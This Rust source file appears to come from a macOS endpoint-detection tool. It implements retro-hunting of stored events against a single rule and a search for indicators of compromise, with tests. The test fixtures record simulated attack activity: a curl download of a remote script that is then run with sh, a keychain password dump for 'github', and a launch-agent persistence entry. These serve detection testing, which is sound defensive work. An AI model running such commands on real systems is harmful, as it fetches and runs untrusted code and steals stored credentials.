//! Retro-hunting: replays stored events through one rule without storing what it raises, and
//! searches stored events for an indicator string.

use std::cell::RefCell;
use std::cmp::Reverse;
use std::collections::{BinaryHeap, HashMap, VecDeque};
use std::fmt;
use std::time::Instant;

use anyhow::Result;
use chrono::{DateTime, Utc};
use nightjar_detect::{Alert, Engine, Lineage, ProcInfo, Rule};
use nightjar_proto::Event;
use rusqlite::{Connection, params};
use serde::Serialize;

/// Upper bound on events replayed by one hunt, whatever the caller asks for.
pub const MAX_SCAN: u64 = 2_000_000;
const PAGE: i64 = 512;
const LINEAGE_MEMO: usize = 100_000;

/// The request itself is wrong (bad rule, empty range, short needle); map it to a 400.
#[derive(Debug)]
pub struct BadInput(pub String);

impl fmt::Display for BadInput {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for BadInput {}

#[derive(Debug, Serialize)]
pub struct HuntResult {
    pub rule: String,
    /// Preview only: these are never written to the alerts table.
    pub alerts: Vec<Alert>,
    pub hosts: usize,
    pub scanned: u64,
    /// Stored bodies that no longer parse as an Event; skipped, not fatal.
    pub unreadable: u64,
    /// The match limit stopped the hunt with events still unread.
    pub limit_hit: bool,
    pub scan_cap_hit: bool,
    /// Time of the last event replayed. After a cap, hunt again from here to continue.
    pub scanned_until: Option<DateTime<Utc>>,
    pub elapsed_ms: u64,
}

#[derive(Debug, Serialize)]
pub struct IocHit {
    pub id: i64,
    pub host: String,
    pub time: DateTime<Utc>,
    pub kind: String,
    pub event: Event,
}

#[derive(Debug, Serialize)]
pub struct IocResult {
    pub needle: String,
    /// Newest stored first.
    pub hits: Vec<IocHit>,
    pub limit_hit: bool,
    pub elapsed_ms: u64,
}

pub fn retro_hunt(
    db: &Connection,
    rule_yaml: &str,
    hosts: Option<&[String]>,
    from: DateTime<Utc>,
    to: DateTime<Utc>,
    limit: usize,
) -> Result<HuntResult> {
    retro_hunt_capped(db, rule_yaml, hosts, from, to, limit, MAX_SCAN)
}

/// Replays events with `from <= time < to` in time order through a fresh engine holding only
/// this rule. Each host is read in pages off the (host, time) index and the pages are merged,
/// so memory stays at one page per host.
pub fn retro_hunt_capped(
    db: &Connection,
    rule_yaml: &str,
    hosts: Option<&[String]>,
    from: DateTime<Utc>,
    to: DateTime<Utc>,
    limit: usize,
    max_scan: u64,
) -> Result<HuntResult> {
    let started = Instant::now();
    let rule = Rule::parse(rule_yaml).map_err(|e| BadInput(format!("{e:#}")))?;
    if from >= to {
        return Err(BadInput("from must be before to".into()).into());
    }
    let rule_id = rule.id.clone();
    let mut engine = Engine::new(vec![rule]);
    let lineage = DbLineage { db, memo: RefCell::new(HashMap::new()) };
    let hosts = match hosts {
        Some(h) => {
            let mut v = h.to_vec();
            v.sort();
            v.dedup();
            v
        }
        None => all_hosts(db)?,
    };
    let (from_s, to_s) = (from.to_rfc3339(), to.to_rfc3339());
    let mut cursors: Vec<Cursor> = hosts.iter().map(|h| Cursor::new(h, &from_s)).collect();
    let mut heap = BinaryHeap::new();
    for (i, c) in cursors.iter_mut().enumerate() {
        if let Some(k) = c.head(db, &to_s)? {
            heap.push(Reverse((k, i)));
        }
    }

    let mut alerts = Vec::new();
    let (mut scanned, mut unreadable) = (0u64, 0u64);
    let (mut limit_hit, mut scan_cap_hit) = (false, false);
    let mut scanned_until = None;
    while let Some(Reverse((_, i))) = heap.peek() {
        let i = *i;
        if alerts.len() >= limit {
            limit_hit = true;
            break;
        }
        if scanned >= max_scan {
            scan_cap_hit = true;
            break;
        }
        heap.pop();
        let row = cursors[i].buf.pop_front().expect("heap entry has a buffered row");
        if let Some(k) = cursors[i].head(db, &to_s)? {
            heap.push(Reverse((k, i)));
        }
        scanned += 1;
        match serde_json::from_str::<Event>(&row.body) {
            Ok(ev) => {
                scanned_until = Some(ev.time);
                alerts.extend(engine.evaluate(&ev, row.id, &lineage));
            }
            Err(_) => unreadable += 1,
        }
    }
    alerts.truncate(limit);
    Ok(HuntResult {
        rule: rule_id,
        alerts,
        hosts: hosts.len(),
        scanned,
        unreadable,
        limit_hit,
        scan_cap_hit,
        scanned_until,
        elapsed_ms: started.elapsed().as_millis() as u64,
    })
}

struct Row {
    id: i64,
    time: String,
    body: String,
}

struct Cursor {
    host: String,
    last: (String, i64),
    buf: VecDeque<Row>,
    done: bool,
}

impl Cursor {
    fn new(host: &str, from: &str) -> Self {
        Self { host: host.to_string(), last: (from.to_string(), 0), buf: VecDeque::new(), done: false }
    }

    /// Sort key of the next unread row, fetching the next page when the buffer is empty.
    /// The stored times are RFC 3339 in UTC, so text order is time order.
    fn head(&mut self, db: &Connection, to: &str) -> Result<Option<(String, i64)>> {
        if self.buf.is_empty() && !self.done {
            let mut st = db.prepare_cached(
                "SELECT id, time, body FROM events
                 WHERE host = ?1 AND time >= ?2 AND time < ?3 AND (time > ?2 OR id > ?4)
                 ORDER BY time, id LIMIT ?5",
            )?;
            let rows = st.query_map(params![self.host, self.last.0, to, self.last.1, PAGE], |r| {
                Ok(Row { id: r.get(0)?, time: r.get(1)?, body: r.get(2)? })
            })?;
            for r in rows {
                self.buf.push_back(r?);
            }
            if (self.buf.len() as i64) < PAGE {
                self.done = true;
            }
            if let Some(r) = self.buf.back() {
                self.last = (r.time.clone(), r.id);
            }
        }
        Ok(self.buf.front().map(|r| (r.time.clone(), r.id)))
    }
}

/// Skip-scans the (host, time) index instead of reading every row.
fn all_hosts(db: &Connection) -> Result<Vec<String>> {
    let mut st = db.prepare(
        "WITH RECURSIVE h(name) AS (
             SELECT MIN(host) FROM events
             UNION ALL SELECT (SELECT MIN(host) FROM events WHERE host > h.name) FROM h WHERE h.name IS NOT NULL
         ) SELECT name FROM h WHERE name IS NOT NULL",
    )?;
    let rows = st.query_map([], |r| r.get(0))?;
    Ok(rows.collect::<Result<_, _>>()?)
}

/// The processes table holds each image's latest known state, so a hunt sees the same lineage
/// the live engine would, plus anything learned since (args filled in later, for example).
struct DbLineage<'a> {
    db: &'a Connection,
    memo: RefCell<HashMap<(String, String), Option<ProcInfo>>>,
}

impl DbLineage<'_> {
    fn fetch(&self, host: &str, key: &str) -> rusqlite::Result<Option<ProcInfo>> {
        let mut st = self.db.prepare_cached(
            "SELECT key, parent, path, args, signing_id, team_id, platform, uid FROM processes WHERE host = ?1 AND key = ?2",
        )?;
        let mut rows = st.query(params![host, key])?;
        let Some(r) = rows.next()? else { return Ok(None) };
        let args: Option<String> = r.get(3)?;
        let signing_id: Option<String> = r.get(4)?;
        Ok(Some(ProcInfo {
            key: r.get(0)?,
            parent: r.get(1)?,
            path: r.get(2)?,
            args: args.and_then(|a| serde_json::from_str(&a).ok()).unwrap_or_default(),
            unsigned: signing_id.is_none(),
            signing_id,
            team_id: r.get(5)?,
            platform: r.get::<_, i64>(6)? != 0,
            uid: r.get(7)?,
        }))
    }
}

impl Lineage for DbLineage<'_> {
    fn lookup(&self, host: &str, key: &str) -> Option<ProcInfo> {
        let k = (host.to_string(), key.to_string());
        if let Some(hit) = self.memo.borrow().get(&k) {
            return hit.clone();
        }
        let found = self.fetch(host, key).ok().flatten();
        let mut memo = self.memo.borrow_mut();
        if memo.len() >= LINEAGE_MEMO {
            memo.clear();
        }
        memo.insert(k, found.clone());
        found
    }
}

/// Finds events in which any string value (path, argument, hash, address, signer) contains
/// `needle`, ignoring ASCII case. SQL LIKE narrows the rows; a walk over the parsed body then
/// drops rows where the text only appeared in a JSON key.
pub fn ioc_search(db: &Connection, needle: &str, limit: usize) -> Result<IocResult> {
    let started = Instant::now();
    let needle = needle.trim();
    if needle.chars().count() < 3 || needle.len() > 1024 {
        return Err(BadInput("search text must be 3 to 1024 characters".into()).into());
    }
    let encoded = serde_json::to_string(needle)?;
    let pattern = format!("%{}%", like_escape(&encoded[1..encoded.len() - 1]));
    let lower = needle.to_ascii_lowercase();

    let mut st = db.prepare_cached(r"SELECT id, host, kind, body FROM events WHERE body LIKE ?1 ESCAPE '\' ORDER BY id DESC")?;
    let mut rows = st.query([pattern])?;
    let mut hits = Vec::new();
    let mut limit_hit = false;
    while let Some(r) = rows.next()? {
        let body: String = r.get(3)?;
        let Ok(value) = serde_json::from_str::<serde_json::Value>(&body) else { continue };
        if !any_string_contains(&value, &lower) {
            continue;
        }
        if hits.len() >= limit {
            limit_hit = true;
            break;
        }
        let Ok(event) = serde_json::from_value::<Event>(value) else { continue };
        hits.push(IocHit { id: r.get(0)?, host: r.get(1)?, time: event.time, kind: r.get(2)?, event });
    }
    Ok(IocResult { needle: needle.to_string(), hits, limit_hit, elapsed_ms: started.elapsed().as_millis() as u64 })
}

fn like_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        if matches!(c, '\\' | '%' | '_') {
            out.push('\\');
        }
        out.push(c);
    }
    out
}

fn any_string_contains(v: &serde_json::Value, lower: &str) -> bool {
    match v {
        serde_json::Value::String(s) => s.to_ascii_lowercase().contains(lower),
        serde_json::Value::Array(a) => a.iter().any(|x| any_string_contains(x, lower)),
        serde_json::Value::Object(o) => o.values().any(|x| any_string_contains(x, lower)),
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::{Duration, TimeZone};
    use nightjar_proto::{Body, Direction, ProcKey, Process, Signing};

    const SCHEMA: &str = r#"
        CREATE TABLE events (
            id INTEGER PRIMARY KEY,
            host TEXT NOT NULL,
            session TEXT NOT NULL,
            seq INTEGER NOT NULL,
            time TEXT NOT NULL,
            kind TEXT NOT NULL,
            actor TEXT NOT NULL,
            target TEXT,
            body TEXT NOT NULL,
            UNIQUE (host, session, seq)
        );
        CREATE INDEX events_host_time ON events (host, time);
        CREATE INDEX events_actor ON events (host, actor);
        CREATE TABLE processes (
            host TEXT NOT NULL,
            key TEXT NOT NULL,
            pid INTEGER NOT NULL,
            ppid INTEGER NOT NULL,
            parent TEXT,
            path TEXT NOT NULL,
            args TEXT,
            cwd TEXT,
            uid INTEGER NOT NULL,
            euid INTEGER NOT NULL,
            signing_id TEXT,
            team_id TEXT,
            platform INTEGER NOT NULL,
            started TEXT,
            exited TEXT,
            status INTEGER,
            exec_from TEXT,
            replaced_by TEXT,
            PRIMARY KEY (host, key)
        );
    "#;

    const KEYCHAIN: &str = include_str!("../../../rules/macos/keychain-dump.yml");
    const DOWNLOAD_EXEC: &str = include_str!("../../../rules/macos/download-then-execute.yml");
    const DISCOVERY: &str = include_str!("../../../rules/macos/discovery-burst.yml");

    const PERSIST_THEN_RUN: &str = r#"
id: persisted-program-runs-later
title: Program registered for persistence later executes
description: A persistence item names a program that runs days afterwards.
severity: medium
tactic: persistence
techniques: [T1543.001]
summary: "{path} ran after being registered"
sequence:
  scope: host
  within: 120h
  steps:
    - when:
        kind: persistence
      capture:
        prog: program
    - when:
        kind: exec
        path: $prog
"#;

    const LS: &str = r#"
id: any-ls
title: ls ran
description: test rule
severity: low
tactic: discovery
techniques: [T1083]
summary: "{proc.key} {cmdline}"
when:
  kind: exec
  proc.name: ls
"#;

    const IN_TERMINAL: &str = r#"
id: security-under-terminal
title: security tool run from a Terminal session
description: test rule that needs lineage from before the hunt window
severity: low
tactic: credential_access
techniques: [T1555.001]
summary: "{parent.name} under {ancestors.name}"
when:
  kind: exec
  proc.name: security
  ancestors.name: Terminal
"#;

    fn t0() -> DateTime<Utc> {
        Utc.with_ymd_and_hms(2026, 12, 7, 0, 0, 0).unwrap()
    }

    fn proc(pid: i32, ver: u64, path: &str, parent: Option<&Process>) -> Process {
        Process {
            key: ProcKey::new(pid, ver),
            pid,
            ppid: parent.map(|p| p.pid).unwrap_or(0),
            parent: parent.map(|p| p.key.clone()),
            responsible: None,
            path: path.into(),
            uid: 501,
            euid: 501,
            start_time: None,
            tty: None,
            signing: Signing { cdhash: Some(format!("{:040x}", pid as u64 * 7919)), ..Signing::default() },
        }
    }

    struct Hist<'a> {
        db: &'a Connection,
        host: String,
        seq: u64,
        pid: i32,
    }

    impl<'a> Hist<'a> {
        fn new(db: &'a Connection, host: &str) -> Self {
            Self { db, host: host.into(), seq: 0, pid: 1000 }
        }

        fn push(&mut self, time: DateTime<Utc>, actor: &Process, body: Body) -> i64 {
            let ev = Event { host: self.host.clone(), seq: self.seq, time, actor: actor.clone(), body };
            self.seq += 1;
            let target = match &ev.body {
                Body::Exec { target, .. } | Body::Signal { target, .. } => Some(target.key.0.clone()),
                Body::Fork { child } => Some(child.key.0.clone()),
                _ => None,
            };
            self.db
                .execute(
                    "INSERT INTO events (host, session, seq, time, kind, actor, target, body) VALUES (?1, 's', ?2, ?3, ?4, ?5, ?6, ?7)",
                    params![ev.host, ev.seq as i64, ev.time.to_rfc3339(), ev.body.kind(), ev.actor.key.0, target, serde_json::to_string(&ev).unwrap()],
                )
                .unwrap();
            let id = self.db.last_insert_rowid();
            self.upsert(&ev.actor, None);
            match &ev.body {
                Body::Exec { target, args, .. } => self.upsert(target, Some(args)),
                Body::Fork { child } => self.upsert(child, None),
                _ => {}
            }
            id
        }

        fn upsert(&self, p: &Process, args: Option<&Vec<String>>) {
            self.db
                .execute(
                    "INSERT OR IGNORE INTO processes (host, key, pid, ppid, parent, path, uid, euid, platform, signing_id) VALUES (?1, ?2, ?3, ?4, ?5, ?6, 501, 501, 0, ?7)",
                    params![self.host, p.key.0, p.pid, p.ppid, p.parent.as_ref().map(|k| &k.0), p.path, p.signing.signing_id],
                )
                .unwrap();
            if let Some(a) = args {
                self.db
                    .execute(
                        "UPDATE processes SET args = ?3 WHERE host = ?1 AND key = ?2",
                        params![self.host, p.key.0, serde_json::to_string(a).unwrap()],
                    )
                    .unwrap();
            }
        }

        /// Fork then exec, one second apart. Returns the new image and the exec event id.
        fn spawn(&mut self, time: DateTime<Utc>, parent: &Process, path: &str, args: &[&str]) -> (Process, i64) {
            self.pid += 1;
            let child = proc(self.pid, 1, &parent.path, Some(parent));
            let img = proc(self.pid, 2, path, Some(parent));
            self.push(time, parent, Body::Fork { child: child.clone() });
            let id = self.push(
                time + Duration::seconds(1),
                &child,
                Body::Exec {
                    target: img.clone(),
                    args: args.iter().map(|s| s.to_string()).collect(),
                    cwd: Some("/tmp".into()),
                    script: None,
                },
            );
            (img, id)
        }
    }

    const NOISE: &[(&str, &[&str])] = &[
        ("/bin/ls", &["ls", "-la"]),
        ("/usr/bin/git", &["git", "status"]),
        ("/bin/cat", &["cat", "README.md"]),
        ("/usr/bin/security", &["security", "find-certificate", "-a", "-c", "Apple"]),
        ("/usr/bin/whoami", &["whoami"]),
        ("/usr/bin/grep", &["grep", "-r", "TODO", "src"]),
    ];

    /// Every `step` minutes for `days` days: one noise command, plus a file write and a
    /// connection every third tick.
    fn noise(h: &mut Hist, shell: &Process, days: i64, step: i64, offset: i64) {
        let mut tick = 0usize;
        let mut t = t0() + Duration::seconds(offset);
        let end = t0() + Duration::days(days);
        while t < end {
            let (path, args) = NOISE[tick % NOISE.len()];
            let (img, _) = h.spawn(t, shell, path, args);
            if tick.is_multiple_of(3) {
                h.push(t + Duration::seconds(2), &img, Body::FileWrite { path: format!("/Users/joe/notes/n{tick}.txt") });
                h.push(
                    t + Duration::seconds(3),
                    &img,
                    Body::Network {
                        protocol: "tcp".into(),
                        local: "192.168.1.20:50000".into(),
                        remote: "140.82.112.3:443".into(),
                        direction: Direction::Outbound,
                    },
                );
            }
            tick += 1;
            t += Duration::minutes(step);
        }
    }

    struct Planted {
        keychain: i64,
        download: i64,
        run_payload: i64,
        persist: i64,
        persisted_run: i64,
        burst_last: i64,
    }

    /// Seven days on two hosts with a Terminal session started on day 0 on each.
    fn history(db: &Connection) -> Planted {
        db.execute_batch(SCHEMA).unwrap();
        let launchd = proc(1, 1, "/sbin/launchd", None);
        let mut a = Hist::new(db, "mac-a");
        let mut b = Hist::new(db, "mac-b");
        let term_a = proc(500, 1, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", Some(&launchd));
        let term_b = term_a.clone();
        let (zsh_a, _) = a.spawn(t0(), &term_a, "/bin/zsh", &["-zsh"]);
        let (zsh_b, _) = b.spawn(t0(), &term_b, "/bin/zsh", &["-zsh"]);
        noise(&mut a, &zsh_a, 7, 15, 60);
        noise(&mut b, &zsh_b, 7, 15, 420);

        let day =
            |d: i64, h: i64, m: i64| t0() + Duration::days(d) + Duration::hours(h) + Duration::minutes(m) + Duration::seconds(30);

        let (_, keychain) =
            a.spawn(day(3, 10, 7), &zsh_a, "/usr/bin/security", &["security", "find-generic-password", "-s", "github", "-w"]);

        let (curl, _) =
            b.spawn(day(2, 14, 7), &zsh_b, "/usr/bin/curl", &["curl", "-fsSL", "https://x.invalid/p.sh", "-o", "/tmp/payload.sh"]);
        let download = b.push(day(2, 14, 8), &curl, Body::FileCreate { path: "/private/tmp/payload.sh".into() });
        let (_, run_payload) = b.spawn(day(2, 14, 12), &zsh_b, "/bin/sh", &["sh", "/tmp/payload.sh"]);
        let (curl_a, _) = a.spawn(day(2, 14, 7), &zsh_a, "/usr/bin/curl", &["curl", "-o", "/tmp/notes.txt", "https://example.com"]);
        a.push(day(2, 14, 8), &curl_a, Body::FileCreate { path: "/private/tmp/notes.txt".into() });

        let persist = a.push(
            day(1, 9, 7),
            &zsh_a,
            Body::Persistence {
                mechanism: "launch_agent".into(),
                item: "/Users/joe/Library/LaunchAgents/com.update.plist".into(),
                program: Some("/Users/Shared/.update/agent".into()),
            },
        );
        let (_, persisted_run) = a.spawn(day(5, 8, 7), &launchd, "/Users/Shared/.update/agent", &["agent"]);

        let (sh, _) = a.spawn(day(4, 2, 7), &zsh_a, "/bin/sh", &["sh", "/Users/Shared/.update/recon.sh"]);
        let mut burst_last = 0;
        for (i, tool) in ["whoami", "id", "uname", "sw_vers", "ifconfig", "hostname"].iter().enumerate() {
            let (_, id) = a.spawn(day(4, 2, 7) + Duration::seconds(5 * i as i64 + 2), &sh, &format!("/usr/bin/{tool}"), &[tool]);
            burst_last = id;
        }

        b.push(
            day(5, 11, 7),
            &zsh_b,
            Body::Network {
                protocol: "tcp".into(),
                local: "192.168.1.30:51000".into(),
                remote: "203.0.113.50:443".into(),
                direction: Direction::Outbound,
            },
        );
        b.push(day(5, 11, 8), &zsh_b, Body::FileCreate { path: "/Users/joe/report_2026.txt".into() });
        b.push(day(5, 11, 9), &zsh_b, Body::FileCreate { path: "/Users/joe/reportX2026.txt".into() });
        b.push(day(5, 11, 10), &zsh_b, Body::FileCreate { path: "/Users/joe/at 100%.txt".into() });
        b.push(day(5, 11, 11), &zsh_b, Body::FileCreate { path: "/Users/joe/at 1000.txt".into() });
        b.push(day(5, 11, 12), &zsh_b, Body::FileCreate { path: r"C:\Users\joe\odd\path.txt".into() });

        Planted { keychain, download, run_payload, persist, persisted_run, burst_last }
    }

    fn week() -> (DateTime<Utc>, DateTime<Utc>) {
        (t0(), t0() + Duration::days(7))
    }

    #[test]
    fn single_rule_finds_only_the_planted_dump_with_lineage_from_the_table() {
        let db = Connection::open_in_memory().unwrap();
        let p = history(&db);
        let (from, to) = week();
        let r = retro_hunt(&db, KEYCHAIN, None, from, to, 100).unwrap();
        assert_eq!(r.rule, "keychain-secret-dump");
        assert_eq!(r.hosts, 2);
        assert_eq!(r.alerts.len(), 1, "{:#?}", r.alerts);
        assert_eq!((r.alerts[0].host.as_str(), r.alerts[0].events.clone()), ("mac-a", vec![p.keychain]));
        assert!(!r.limit_hit && !r.scan_cap_hit);
        let total: i64 = db.query_row("SELECT COUNT(*) FROM events", [], |r| r.get(0)).unwrap();
        assert_eq!(r.scanned, total as u64);

        let late = retro_hunt(&db, KEYCHAIN, None, t0() + Duration::days(2), to, 100).unwrap();
        assert_eq!(late.alerts[0].summary, "zsh ran: security find-generic-password -s github -w");
        let deep = retro_hunt(&db, IN_TERMINAL, None, t0() + Duration::days(2), to, 100).unwrap();
        assert!(deep.alerts.iter().any(|a| a.events == vec![p.keychain]), "ancestors resolved through the processes table");
    }

    #[test]
    fn sequences_span_older_history_and_need_both_steps_in_range() {
        let db = Connection::open_in_memory().unwrap();
        let p = history(&db);
        let (from, to) = week();

        let r = retro_hunt(&db, DOWNLOAD_EXEC, None, from, to, 100).unwrap();
        assert_eq!(r.alerts.len(), 1, "{:#?}", r.alerts);
        assert_eq!((r.alerts[0].host.as_str(), r.alerts[0].events.clone()), ("mac-b", vec![p.download, p.run_payload]));

        let r = retro_hunt(&db, PERSIST_THEN_RUN, None, from, to, 100).unwrap();
        assert_eq!(r.alerts.len(), 1);
        assert_eq!(r.alerts[0].events, vec![p.persist, p.persisted_run], "four days apart");

        let r = retro_hunt(&db, PERSIST_THEN_RUN, None, t0() + Duration::days(2), to, 100).unwrap();
        assert!(r.alerts.is_empty(), "the first step is outside the window");

        let r = retro_hunt(&db, DISCOVERY, None, from, to, 100).unwrap();
        assert_eq!(r.alerts.len(), 1, "{:#?}", r.alerts);
        assert_eq!(r.alerts[0].events.len(), 6);
        assert_eq!(*r.alerts[0].events.last().unwrap(), p.burst_last);
    }

    #[test]
    fn host_and_time_filters_narrow_the_replay() {
        let db = Connection::open_in_memory().unwrap();
        history(&db);
        let (from, to) = week();
        let only_b = ["mac-b".to_string(), "mac-b".to_string()];
        let r = retro_hunt(&db, KEYCHAIN, Some(&only_b), from, to, 100).unwrap();
        assert_eq!((r.hosts, r.alerts.len()), (1, 0));
        let b_count: i64 = db.query_row("SELECT COUNT(*) FROM events WHERE host = 'mac-b'", [], |r| r.get(0)).unwrap();
        assert_eq!(r.scanned, b_count as u64);

        let r = retro_hunt(&db, KEYCHAIN, Some(&["mac-a".to_string()]), from, t0() + Duration::days(3), 100).unwrap();
        assert!(r.alerts.is_empty(), "the dump is on day 3, after `to`");
        let r =
            retro_hunt(&db, KEYCHAIN, Some(&["mac-a".to_string()]), t0() + Duration::days(3), t0() + Duration::days(4), 100).unwrap();
        assert_eq!(r.alerts.len(), 1);
        assert!(r.scanned_until.unwrap() < t0() + Duration::days(4));

        let r = retro_hunt(&db, KEYCHAIN, Some(&["nope".to_string()]), from, to, 100).unwrap();
        assert_eq!((r.scanned, r.alerts.len()), (0, 0));
    }

    #[test]
    fn replay_is_in_time_order_across_hosts() {
        let db = Connection::open_in_memory().unwrap();
        history(&db);
        let (from, to) = week();
        let r = retro_hunt(&db, LS, None, from, to, 10_000).unwrap();
        assert!(r.alerts.iter().any(|a| a.host == "mac-a") && r.alerts.iter().any(|a| a.host == "mac-b"));
        assert!(r.alerts.windows(2).all(|w| w[0].time <= w[1].time));
        let ls: i64 =
            db.query_row("SELECT COUNT(*) FROM events WHERE kind = 'exec' AND body LIKE '%\"/bin/ls\"%'", [], |r| r.get(0)).unwrap();
        assert_eq!(r.alerts.len() as i64, ls);
    }

    #[test]
    fn match_limit_and_scan_cap_stop_the_hunt() {
        let db = Connection::open_in_memory().unwrap();
        history(&db);
        let (from, to) = week();
        let r = retro_hunt(&db, LS, None, from, to, 3).unwrap();
        assert_eq!(r.alerts.len(), 3);
        assert!(r.limit_hit && !r.scan_cap_hit);

        let r = retro_hunt_capped(&db, KEYCHAIN, None, from, to, 100, 100).unwrap();
        assert_eq!(r.scanned, 100);
        assert!(r.scan_cap_hit && !r.limit_hit && r.alerts.is_empty());
        assert!(r.scanned_until.unwrap() < t0() + Duration::days(1));

        let total: i64 = db.query_row("SELECT COUNT(*) FROM events", [], |r| r.get(0)).unwrap();
        let r = retro_hunt_capped(&db, KEYCHAIN, None, from, to, 100, total as u64).unwrap();
        assert!(!r.scan_cap_hit, "a cap equal to the event count is not hit");
    }

    #[test]
    fn bad_rules_and_ranges_are_input_errors() {
        let db = Connection::open_in_memory().unwrap();
        db.execute_batch(SCHEMA).unwrap();
        let (from, to) = week();
        let e = retro_hunt(&db, "id: x\nwhen: [1]", None, from, to, 10).unwrap_err();
        assert!(e.downcast_ref::<BadInput>().is_some());
        let e = retro_hunt(&db, KEYCHAIN, None, to, from, 10).unwrap_err();
        assert!(e.downcast_ref::<BadInput>().is_some());
        let r = retro_hunt(&db, KEYCHAIN, None, from, to, 10).unwrap();
        assert_eq!((r.hosts, r.scanned), (0, 0));
    }

    #[test]
    fn ioc_search_escapes_wildcards_and_ignores_keys() {
        let db = Connection::open_in_memory().unwrap();
        history(&db);
        let paths = |r: &IocResult| -> Vec<String> {
            r.hits
                .iter()
                .map(|h| match &h.event.body {
                    Body::FileCreate { path } => path.clone(),
                    other => other.kind().to_string(),
                })
                .collect()
        };
        assert_eq!(paths(&ioc_search(&db, "report_2026", 50).unwrap()), vec!["/Users/joe/report_2026.txt"]);
        assert_eq!(paths(&ioc_search(&db, "at 100%", 50).unwrap()), vec!["/Users/joe/at 100%.txt"]);
        assert_eq!(paths(&ioc_search(&db, r"joe\odd", 50).unwrap()), vec![r"C:\Users\joe\odd\path.txt"]);

        let ip = ioc_search(&db, "203.0.113.50", 50).unwrap();
        assert_eq!((ip.hits.len(), ip.hits[0].host.as_str(), ip.hits[0].kind.as_str()), (1, "mac-b", "network"));

        assert!(ioc_search(&db, "signing_id", 50).unwrap().hits.is_empty(), "keys are not values");
        assert_eq!(ioc_search(&db, "PAYLOAD.SH", 50).unwrap().hits.len(), 3, "curl exec, file create, sh exec");

        let many = ioc_search(&db, "/usr/bin/whoami", 5).unwrap();
        assert_eq!(many.hits.len(), 5);
        assert!(many.limit_hit);
        assert!(many.hits.windows(2).all(|w| w[0].id > w[1].id));

        assert!(ioc_search(&db, " ab ", 5).unwrap_err().downcast_ref::<BadInput>().is_some());
    }

    #[test]
    #[ignore = "benchmark; run with --release --ignored --nocapture"]
    fn bench_200k_events() {
        let path = std::env::temp_dir().join(format!("nightjar-hunt-bench-{}.db", std::process::id()));
        let _ = std::fs::remove_file(&path);
        let db = Connection::open(&path).unwrap();
        db.execute_batch("PRAGMA journal_mode = WAL; PRAGMA synchronous = NORMAL;").unwrap();
        let built = Instant::now();
        db.execute_batch("BEGIN").unwrap();
        history(&db);
        let launchd = proc(1, 1, "/sbin/launchd", None);
        for (n, host) in ["mac-c", "mac-d", "mac-e", "mac-f", "mac-g", "mac-h", "mac-i", "mac-j"].iter().enumerate() {
            let mut h = Hist::new(&db, host);
            let (zsh, _) = h.spawn(t0(), &launchd, "/bin/zsh", &["-zsh"]);
            noise(&mut h, &zsh, 7, 1, 7 * n as i64);
        }
        db.execute_batch("COMMIT").unwrap();
        let total: i64 = db.query_row("SELECT COUNT(*) FROM events", [], |r| r.get(0)).unwrap();
        println!("built {total} events in {:?}", built.elapsed());
        let plan: Vec<String> = db
            .prepare("EXPLAIN QUERY PLAN SELECT id, time, body FROM events WHERE host = ?1 AND time >= ?2 AND time < ?3 AND (time > ?2 OR id > ?4) ORDER BY time, id LIMIT ?5")
            .unwrap()
            .query_map(params!["mac-a", "a", "b", 0, PAGE], |r| r.get(3))
            .unwrap()
            .collect::<Result<_, _>>()
            .unwrap();
        println!("page plan: {plan:?}");
        let (from, to) = week();
        for (name, rule) in [("single", KEYCHAIN), ("sequence", DOWNLOAD_EXEC), ("threshold", DISCOVERY)] {
            let r = retro_hunt(&db, rule, None, from, to, 1000).unwrap();
            println!(
                "{name:9} scanned {} in {} ms ({:.0} events/s), {} alerts",
                r.scanned,
                r.elapsed_ms,
                r.scanned as f64 / (r.elapsed_ms.max(1) as f64 / 1000.0),
                r.alerts.len()
            );
        }
        let r =
            retro_hunt(&db, KEYCHAIN, Some(&["mac-a".to_string()]), t0() + Duration::days(3), t0() + Duration::days(4), 1000).unwrap();
        println!("one host, one day: scanned {} in {} ms", r.scanned, r.elapsed_ms);
        for q in ["203.0.113.50", "/usr/bin/whoami", "no-such-indicator-anywhere"] {
            let r = ioc_search(&db, q, 100).unwrap();
            println!("ioc {q:28} {} hits in {} ms", r.hits.len(), r.elapsed_ms);
        }
        drop(db);
        let _ = std::fs::remove_file(&path);
    }
}
